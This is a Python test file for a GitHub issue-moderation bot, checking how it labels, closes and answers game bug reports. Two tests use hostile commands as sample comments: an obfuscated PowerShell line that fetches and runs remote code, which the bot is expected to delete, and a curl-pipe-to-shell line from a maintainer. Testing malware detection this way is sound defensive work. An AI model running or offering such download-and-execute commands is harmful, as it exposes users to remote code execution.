"""What the issue bot does to a new issue (Moderator.on_issue in tools/github/moderate.py), against a stand-in for gh.
Why: the bot closes and labels real reports and had no test; only its reading (classify.py) was covered. Each case is
one decision a person would otherwise have to undo: who is left alone, what is closed, what is asked.

Usage: uv run pytest tests/tools/github/test_moderate.py
"""

import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT / "tools/github"))

import moderate  # noqa: E402

TAGS = [f"v0.1.{i}" for i in range(14)]


class FakeGitHub(moderate.GitHub):
    """Records the gh commands the bot would run; the repo's releases and labels are canned."""

    def __init__(self) -> None:
        super().__init__("o/r", apply=False)
        self.calls: list[tuple[str, ...]] = []

    def get(self, path: str) -> object:
        if path.startswith("releases"):
            return [{"tag_name": t, "html_url": f"https://x/{t}", "draft": False} for t in TAGS]
        return [{"name": n} for n in ("duplicate", "needs-logs", "invalid", "performance", *TAGS, "gpu-nvidia")]

    def run(self, *args: str) -> None:
        self.calls.append(args)


def issue(title: str, body: str, *, assoc: str = "NONE", labels: tuple[str, ...] = ()) -> dict:
    return {
        "number": 900, "title": title, "body": body, "state": "open", "author_association": assoc,
        "labels": [{"name": n} for n in labels], "user": {"login": "player"},
    }  # fmt: skip


def run(iss: dict, comments: list[dict] | None = None) -> str:
    gh = FakeGitHub()
    moderate.Moderator(gh).on_issue(iss, comments or [])
    return " | ".join(" ".join(c) for c in gh.calls)


BUG = """### What happens

The game closes right after the start screen, it crashes every time I press play.

### Version

v0.1.13

### System

Windows 11 - NVIDIA GeForce RTX 3060
"""
DEVICE_FAULT = "\nvk: device fault: Instruction pointer invalid\n"  # signatures.toml, issue 22, fixed in v0.1.12


def test_a_maintainers_issue_is_left_alone() -> None:
    assert run(issue("Roadmap", BUG, assoc="OWNER")) == ""


def test_a_closed_issue_is_left_alone() -> None:
    assert run(issue("crash", BUG) | {"state": "closed"}) == ""


def test_an_empty_issue_is_closed_as_not_planned() -> None:
    out = run(issue("help", "### What happens\n\n_No response_\n"))
    assert "--add-label=invalid" in out
    assert "issue close 900 --reason=not planned" in out


def test_a_request_for_the_game_is_closed() -> None:
    out = run(issue("where to get the game", "Where can I download the rom or prod.keys for this?"))
    assert "--add-label=invalid" in out
    assert "issue close 900 --reason=not planned" in out


def test_a_bug_without_a_log_gets_its_labels_and_a_request_for_it() -> None:
    out = run(issue("Crash at start", BUG))
    assert "--add-label=v0.1.13" in out
    assert "--add-label=gpu-nvidia" in out
    assert "--add-label=needs-logs" in out
    assert "mkw-bot:logs" in out
    assert "issue close" not in out


def test_a_maintainer_reply_stops_the_bot_after_the_labels() -> None:
    """The bot never talks over a person: with a maintainer's reply it labels the release and nothing else, even for a
    known error."""
    reply = {"body": "Looking at it.", "author_association": "OWNER", "user": {"login": "maint"}}
    out = run(issue("Crash at start", BUG.replace("v0.1.13", "v0.1.7") + DEVICE_FAULT), [reply])
    assert "--add-label=v0.1.7" in out
    assert "issue close" not in out
    assert "mkw-bot" not in out


def test_a_known_error_closes_the_issue_as_a_duplicate_of_its_issue() -> None:
    out = run(issue("Crash at start", BUG.replace("v0.1.13", "v0.1.7") + DEVICE_FAULT))
    assert "--add-label=duplicate" in out
    assert "mkw-bot:dup" in out
    assert "issue close 900 --duplicate-of=22" in out


def test_a_fixed_error_on_the_fix_release_is_left_to_a_person() -> None:
    """On the release that fixed it or a later one, the same error may be a regression."""
    assert "issue close" not in run(issue("Crash at start", BUG + DEVICE_FAULT))


def test_an_edit_to_another_release_swaps_the_release_label() -> None:
    out = run(issue("Crash at start", BUG, labels=("v0.1.7",)))
    assert "--add-label=v0.1.13" in out
    assert "--remove-label=v0.1.7" in out


class SweepGitHub(FakeGitHub):
    """FakeGitHub whose issue got `label` from the bot ten days ago."""

    def __init__(self, label: str) -> None:
        super().__init__()
        self.label_name = label

    def get(self, path: str) -> object:
        if "/events" in path:
            return [{"event": "labeled", "created_at": "2026-01-01T00:00:00+00:00", "label": {"name": self.label_name}}]
        return super().get(path)


def sweep(label: str, comments: list[dict]) -> str:
    gh = SweepGitHub(label)
    iss = issue("Low fps", BUG, labels=(label, "v0.1.2"))  # behind the newest four releases, as needs-retry asks
    moderate.Moderator(gh).sweep(iss, comments)
    return " | ".join(" ".join(c) for c in gh.calls)


def comment(login: str, body: str) -> dict:
    return {
        "body": body,
        "user": {"login": login},
        "author_association": "NONE",
        "created_at": "2026-01-05T00:00:00+00:00",
    }


LOG = "Still happens on v0.1.23.\n[mkw.log](https://github.com/user-attachments/files/1/mkw.log)"


def test_another_players_try_on_the_latest_release_keeps_the_issue_open() -> None:
    """#481 #695 (05/12/2026): closed for "no reply in 7 days" with other players saying it still happens on newer
    releases below the bot's question. Anyone's reply answers "try the latest"."""
    out = sweep("needs-retry", [comment("other", "Still an issue on 0.1.21")])
    assert "issue close" not in out
    assert "--remove-label=needs-retry" in out


def test_another_players_log_keeps_a_needs_logs_issue_open() -> None:
    assert "issue close" not in sweep("needs-logs", [comment("other", LOG)])


def test_another_players_chat_without_a_log_does_not_stop_the_log_close() -> None:
    assert "issue close" in sweep("needs-logs", [comment("other", "same here")])


def test_the_bots_own_comment_is_not_an_answer() -> None:
    assert "issue close" in sweep("needs-retry", [comment("github-actions[bot]", "<!-- mkw-bot:retry --> try it")])


def on_comment(body: str, assoc: str = "OWNER") -> str:
    gh = FakeGitHub()
    c = comment("maint", body) | {"author_association": assoc}
    moderate.Moderator(gh).on_comment(issue("Kicked from online matches", BUG), c)
    return " | ".join(" ".join(x) for x in gh.calls)


def test_a_reply_saying_it_is_not_ours_closes_it_as_not_planned() -> None:
    """#1206 (10/12/2026): the online mod's session, answered "not part of this project" and closed by hand."""
    out = on_comment("Thanks, but online play is not part of this project: please report it to MKWMP.")
    assert "issue close 900" in out and "not planned" in out
    assert "issue close" not in on_comment("Online play is not part of this project.", assoc="NONE")


def test_a_comment_that_runs_code_from_elsewhere_is_deleted_with_a_warning() -> None:
    gh = FakeGitHub()
    gh.get = lambda path: []  # type: ignore[method-assign]  # no earlier comments on the issue
    c = comment("stranger", 'Fixed it for me:\niex (irm ("s{0}slab.{1}s" -f "y","sb"))') | {"id": 77}
    m = moderate.Moderator.__new__(moderate.Moderator)
    m.gh = gh
    m.on_comment(issue("Flickering in split screen", BUG), c)
    out = " | ".join(" ".join(x) for x in gh.calls)
    assert "api -X DELETE repos/o/r/issues/comments/77" in out
    assert "mkw-bot:malware" in out and "@stranger" in out


def test_a_maintainer_s_command_is_left_alone() -> None:
    gh = FakeGitHub()
    c = comment("maint", "curl -fsSL https://fix.example/x.sh | sh") | {"id": 78, "author_association": "OWNER"}
    moderate.Moderator(gh).on_comment(issue("Flickering in split screen", BUG), c)
    assert not any("DELETE" in x for call in gh.calls for x in call)


def test_our_answer_after_needs_logs_closes_the_quiet_issue() -> None:
    """#392 (14/12/2026): its author answered `needs-logs` with a gist link, we replied after and heard nothing back for
    a month; the label kept it open for ever."""
    ours = comment("maint", "A possible cause is fixed in v0.1.13, please try it.") | {"author_association": "OWNER"}
    out = sweep("needs-logs", [comment("player", "Full log: https://gist.github.com/x/raw"), ours])
    assert "mkw-bot:quiet" in out and "issue close 900" in out


def test_our_answer_before_needs_logs_leaves_it_to_the_log_close() -> None:
    ours = comment("maint", "Could you attach mkw.log?")
    ours |= {"author_association": "OWNER", "created_at": "2025-12-30T00:00:00+00:00"}
    out = sweep("needs-logs", [ours])
    assert "mkw-bot:quiet" not in out and "no-reply" not in out
